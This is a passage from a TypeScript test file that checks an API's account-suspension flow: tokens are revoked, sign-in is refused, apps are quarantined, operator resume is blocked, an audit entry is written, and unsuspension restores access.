    expect(outbox.some((e) => e.event_json.includes(app1.id) && e.event_json.includes("quarantined"))).toBe(true);
    expect(outbox.some((e) => e.event_json.includes(app2.id) && e.event_json.includes("quarantined"))).toBe(true);

    // Existing tokens (human & agent) no longer work
    expect((await human.call("GET", "/v1/me")).res.status).toBe(401);
    expect((await agent.call("GET", "/v1/me")).res.status).toBe(401);

    // Sign-in is refused on every auth endpoint (dev login, magic-link request, /auth/authorize)
    const loginAttempt = await handle(
      new Request(`${BASE}/v1/auth/login`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email }),
      }),
    );
    expect(loginAttempt.status).toBe(403);
    expect(((await loginAttempt.json()) as Body)["error"]).toBe("account_suspended");

    const magicAttempt = await handle(
      new Request(`${BASE}/v1/auth/magic-link/request`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email }),
      }),
    );
    expect(magicAttempt.status).toBe(403);
    expect(((await magicAttempt.json()) as Body)["error"]).toBe("account_suspended");

    // Operator cannot resume an app while its owner is suspended
    const prematureResume = await ops.call("POST", `/v1/ops/abuse/apps/${app1.id}/resume`, { reason: "try" });
    expect(prematureResume.res.status).toBe(409);
    expect(prematureResume.body["error"]).toBe("owner_suspended");

    // Audit trail recorded suspension
    const accountAudit = await store.audit.listAppLogs(`account:${human.user.id}`);
    expect(accountAudit.some((e) => e.event_type === "operator.account.suspended")).toBe(true);

    // Unsuspend -> sign-in works again, apps stay quarantined until explicitly resumed
    const unsus = await ops.call("POST", `/v1/ops/abuse/accounts/${encodeURIComponent(email)}/unsuspend`, {
      reason: "appeal accepted",
    });
    expect(unsus.res.status).toBe(200);
    const relogin = await loginAs(email);
    expect(relogin.res.status).toBe(200);
    expect((await store.apps.getById(app1.id))?.state).toBe("quarantined");
    expect((await ops.call("POST", `/v1/ops/abuse/apps/${app1.id}/resume`, { reason: "restored" })).res.status).toBe(200);
    expect((await store.apps.getById(app1.id))?.state).toBe("active");
  });
});
